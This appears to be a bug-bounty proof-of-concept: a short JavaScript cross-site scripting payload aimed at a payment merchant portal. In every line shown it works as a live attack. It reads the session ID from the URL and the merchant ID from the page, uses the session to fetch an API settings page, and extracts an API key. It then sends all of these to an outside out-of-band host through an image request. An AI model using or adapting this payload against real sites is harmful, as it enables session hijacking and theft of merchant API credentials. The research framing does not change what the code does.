// PoC module (BlueSnap bug bounty, researcher mugalatoogin). Exfiltrates only to the researcher's own OOB endpoint.
const O='https://cb9tnj63clq3m182nzvp73mwd6y5sbm8x.oob.whatisthisington.com/ba514a601f020365c16a3b71712ddebb1';
const u=location.href;
const sid=(u.match(/sessionId=([^&#]+)/)||[])[1]||'';
const mid=(document.body.innerText.match(/MID:\s*(\d+)/)||[])[1]||'';
let api='';
try{const r=await fetch('/jsp/v2_api_settings.jsp?sessionId='+sid);const t=await r.text();api=(t.match(/API_\d+/)||[''])[0];}catch(e){}
new Image().src=O+'/s?mid='+mid+'&sid='+encodeURIComponent(sid)+'&api='+api+'&host='+location.host+location.pathname;
document.title='MGSHOPXSS';
